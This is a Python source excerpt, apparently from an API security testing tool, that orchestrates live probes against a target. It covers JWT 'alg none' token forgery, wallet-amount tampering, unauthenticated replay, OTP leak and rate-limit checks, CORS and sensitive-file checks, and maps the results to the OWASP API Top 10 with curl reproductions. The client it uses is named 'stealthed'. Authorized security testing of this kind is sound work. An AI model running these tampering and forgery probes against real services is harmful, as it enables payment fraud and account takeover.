        if check == "jwt_alg_none_tamper":
            return await _jwt_check(client, target, balance_check_url, token, method)
        if check == "unauth_replay":
            return await _unauth_check(
                client, target, balance_check_url, token,
                float(original_amount), sample_payload, method,
            )
    raise ValueError(f"Unsupported check_type: {check}")


# ---------------------------------------------------------------------------
# OWASP API Security Top 10 matrix
# ---------------------------------------------------------------------------
OWASP_DEFINITIONS = (
    ("API1:2023", "Broken Object Level Authorization", ("idor_user_swap", "unauth_replay")),
    ("API2:2023", "Broken Authentication", ("jwt_alg_none_tamper", "refresh_token_reuse", "otp_weak_backdoor")),
    ("API3:2023", "Broken Object Property Level Authorization", ("mass_assignment_admin", "wallet_amount_tamper", "negative_amount_tamper")),
    ("API4:2023", "Unrestricted Resource Consumption", ("otp_rate_limit", "race_condition_burst")),
    ("API5:2023", "Broken Function Level Authorization", ("mass_assignment_admin", "idor_user_swap")),
    ("API6:2023", "Unrestricted Access to Sensitive Business Flows", ("wallet_amount_tamper", "webhook_signature_spoof", "race_condition_burst", "float_precision_tamper")),
    ("API7:2023", "Server Side Request Forgery", ()),
    ("API8:2023", "Security Misconfiguration", ("cors_credential_leak", "sensitive_file_exposure", "http_param_pollution")),
    ("API9:2023", "Improper Inventory Management", ("sensitive_file_exposure",)),
    ("API10:2023", "Unsafe Consumption of APIs", ("webhook_signature_spoof",)),
)


def build_owasp_api_matrix(checks: list[dict] | None = None, discovery: dict | None = None) -> dict:
    by_type = {str(item.get("check_type")): item for item in (checks or [])}
    items = []
    for api_id, name, related in OWASP_DEFINITIONS:
        related_ids = tuple(related) if isinstance(related, (tuple, list)) else ((related,) if related else ())
        candidates = [by_type[key] for key in related_ids if key in by_type]
        executed = [c for c in candidates if c.get("applicable") is not False]
        check = None
        if any(c.get("vulnerable") is True for c in executed):
            check = next(c for c in executed if c.get("vulnerable") is True)
        elif executed:
            check = executed[0]
        elif candidates:
            check = candidates[0]
        if check is None:
            status = "NOT_TESTED"
            evidence_en = "Not exercised in this run; no live probe was performed for this category."
            evidence_hi = "Is run me test nahi hua; is category ke liye live probe nahi chala."
        elif check.get("applicable") is False and not any(c.get("vulnerable") is True for c in executed):
            status = "NOT_TESTED"
            evidence_en = str(check.get("reason") or "Check was not applicable.")
            evidence_hi = str(check.get("explanation_hi") or "Check applicable nahi tha.")
        elif check.get("vulnerable") is True:
            status = "VULNERABLE"
            evidence_en = str(check.get("explanation_en") or "")
            evidence_hi = str(check.get("explanation_hi") or "")
        else:
            status = "PROTECTED"
            evidence_en = str(check.get("explanation_en") or "")
            evidence_hi = str(check.get("explanation_hi") or "")
        items.append(
            {
                "id": api_id,
                "name": name,
                "status": status,
                "related_check": ",".join(related_ids),
                "evidence_en": evidence_en,
                "evidence_hi": evidence_hi,
            }
        )
    summary = {
        "vulnerable": sum(1 for item in items if item["status"] == "VULNERABLE"),
        "protected": sum(1 for item in items if item["status"] == "PROTECTED"),
        "not_tested": sum(1 for item in items if item["status"] == "NOT_TESTED"),
    }
    return {
        "framework": "OWASP API Security Top 10 (2023)",
        "generated_at": datetime.utcnow().isoformat(),
        "items": items,
        "summary": summary,
        "discovery_verified_count": int((discovery or {}).get("verified_count") or 0),
    }


def practical_summary(checks: list[dict]) -> dict:
    vulnerable = [item.get("check_type") for item in checks if item.get("vulnerable") is True]
    not_tested = [
        item.get("check_type")
        for item in checks
        if item.get("applicable") is False or item.get("executed") is False
    ]
    return {
        "total_checks": len(checks),
        "vulnerable_count": len(vulnerable),
        "protected_count": max(0, len(checks) - len(vulnerable) - len(not_tested)),
        "not_tested_count": len(not_tested),
        "vulnerable_checks": vulnerable,
        "verdict": "VULNERABLE" if vulnerable else "PROTECTED",
    }


# ---------------------------------------------------------------------------
# Auto-full-audit bridge (reuse tamper proof, add new OTP checks when supplied)
# ---------------------------------------------------------------------------
def _derived_wallet_check(
    tamper: dict,
    target: str,
    token: str,
    original: float,
    tampered: float,
    method: str,
    sample_payload: dict | None,
) -> dict:
    raw = tamper.get("tampered_request") or {}
    payload, _ = _tamper_payload(sample_payload, original, tampered)
    vulnerable = tamper.get("verdict") == "VULNERABLE_AMOUNT_CREDITED"
    return _check_result(
        "wallet_amount_tamper",
        vulnerable=vulnerable,
        http_status=raw.get("status") or 0,
        endpoint=raw.get("url") or target,
        method=method,
        before_balance=tamper.get("before_balance"),
        after_balance=tamper.get("after_balance"),
        diff_balance=tamper.get("diff_balance"),
        raw_request_curl=_curl_request(method, target, _base_headers(token, True), payload),
        raw_response_json=raw.get("body_preview") or "",
        extra={
            "derived_from": "run_all_in_one_tamper_poc",
            "confirms_tampered_amount": raw.get("confirms_tampered_amount"),
            "static_html_endpoint": raw.get("static_html_endpoint"),
            "payload_sent": payload,
        },
    )


def _derived_jwt_check(tamper: dict, target: str, token: str, balance_url: str) -> dict:
    token_check = tamper.get("token_tamper_check") or {}
    alg = token_check.get("alg_none") or {}
    bad = token_check.get("tampered_signature") or {}
    skipped = bool(alg.get("skipped") and bad.get("skipped"))
    vulnerable = bool(alg.get("accepted") or bad.get("accepted"))
    return _check_result(
        "jwt_alg_none_tamper",
        vulnerable=vulnerable,
        http_status=(alg.get("status") if alg.get("status", 0) > 0 else bad.get("status") or 0),
        endpoint=balance_url or target,
        method="GET",
        raw_request_curl=_curl_request(
            "GET", balance_url or target, _base_headers("$FORGED_ALG_NONE_TOKEN", True), None
        ),
        raw_response_json=(alg.get("body_preview") or bad.get("body_preview") or ""),
        extra={
            "derived_from": "run_all_in_one_tamper_poc",
            "applicable": bool(token_check.get("jwt_present")) and not skipped,
            "skipped": skipped,
            "reason": alg.get("reason") or bad.get("reason") or "",
            "alg_none": alg,
            "bad_signature": bad,
            "token_masked": mask_token(token),
        },
    )


def _derived_unauth_check(tamper: dict, target: str, token: str, method: str, sample_payload, original: float) -> dict:
    unauth = tamper.get("unauth_check") or {}
    replay = tamper.get("replay_check") or {}
    payload, _ = _tamper_payload(sample_payload, original, original)
    vulnerable = bool(unauth.get("accepted_without_auth")) or bool(replay.get("credited_again"))
    return _check_result(
        "unauth_replay",
        vulnerable=vulnerable,
        http_status=unauth.get("status") or 0,
        endpoint=unauth.get("url") or target,
        method=method,
        before_balance=tamper.get("before_balance"),
        after_balance=tamper.get("after_balance"),
        diff_balance=tamper.get("diff_balance"),
        raw_request_curl=_curl_request(method, target, {"Content-Type": "application/json"}, payload),
        raw_response_json=unauth.get("body_preview") or "",
        extra={
            "derived_from": "run_all_in_one_tamper_poc",
            "unauth_accepted": bool(unauth.get("accepted_without_auth")),
            "replay_status": replay.get("status"),
            "idempotency_guard_present": bool(replay.get("guard_present")),
            "credited_again": bool(replay.get("credited_again")),
            "replay_skipped_due_to_credit": bool(replay.get("skipped_due_to_credit")),
            "token_masked": mask_token(token),
        },
    )


async def build_practical_lab_from_tamper(
    tamper: dict,
    target_url: str,
    balance_check_url: str = "",
    auth_token: str = "",
    test_phone: str = "",
    test_otp: str = "",
    login_url: str = "",
    original_amount: float = 10,
    tampered_amount: float = 500,
    sample_payload: dict | None = None,
    method: str = "POST",
    discovery: dict | None = None,
    run_otp_checks: bool = True,
) -> dict:
    token = _clean_token(auth_token)
    checks = [
        _derived_wallet_check(
            tamper, target_url, token, float(original_amount), float(tampered_amount),
            method, sample_payload,
        ),
        _derived_jwt_check(tamper, target_url, token, balance_check_url),
        _derived_unauth_check(tamper, target_url, token, method, sample_payload, float(original_amount)),
    ]
    otp_checks: list[dict] = []
    if test_phone and _digits(test_phone) and run_otp_checks:
        target_ok = bool(target_url)
        if target_ok:
            timeout = httpx.Timeout(14.0, connect=6.0)
            try:
                async with create_stealthed_async_client(timeout=timeout, follow_redirects=False) as client:
                    send = await _send_otp_core(client, target_url, test_phone, token)
                    checks.append(
                        _check_result(
                            "otp_response_leak",
                            vulnerable=bool(send.get("otp_leaked_in_response")),
                            http_status=send.get("http_status") or 0,
                            endpoint=send.get("endpoint_used") or target_url,
                            method="POST",
                            raw_request_curl=send.get("raw_request_curl") or "",
                            raw_response_json=send.get("raw_response_json") or "",
                            extra={
                                "derived_from": "live_otp_probe",
                                "otp_leaked_in_response": bool(send.get("otp_leaked_in_response")),
                                "leaked_otp_field": send.get("leaked_otp_field") or "",
                            },
                        )
                    )
                    checks.append(await _otp_weak_check(client, target_url, test_phone, login_url))
                    checks.append(await _otp_rate_check(client, target_url, test_phone, login_url))
                    checks.append(await _cors_check(client, target_url, balance_check_url))
                    checks.append(await _sensitive_files_check(client, target_url))
            except Exception as exc:
                for check_type in ("otp_response_leak", "otp_weak_backdoor", "otp_rate_limit"):
                    checks.append(
                        _check_result(
                            check_type,
                            vulnerable=False,
                            extra={"executed": False, "applicable": False, "reason": type(exc).__name__},
                        )
                    )
    for check_type in PRACTICAL_CHECK_TYPES:
        if any(item.get("check_type") == check_type for item in checks):
            continue
        reason = (
            "Authorized test phone number not supplied for OTP checks"
            if check_type in ("otp_response_leak", "otp_weak_backdoor", "otp_rate_limit")
            else "Run this check from the 1-tap Practical PoC Lab"
        )
        checks.append(
            _check_result(
                check_type,
                vulnerable=False,
                extra={
                    "executed": False,
                    "applicable": False,
                    "reason": reason,
                },
            )
        )
    matrix = build_owasp_api_matrix(checks, discovery)
    chains = synthesize_attack_chains(checks)
    return {
        "ok": True,
        "engine": "kavach-practical-lab-v5.5.0",
        "checks": checks,
        "summary": practical_summary(checks),
        "owasp_api_top10": matrix,
        "attack_chains": chains,
        "phone_masked": _mask_phone(test_phone) if test_phone else "",
        "otp_supplied": bool((test_otp or "").strip()),
        "safety": {
            "authorized_test_account_required": True,
            "static_html_200_rejected": True,
            "raw_token_stored": False,
            "probe_budget_bounded": True,
        },
    }
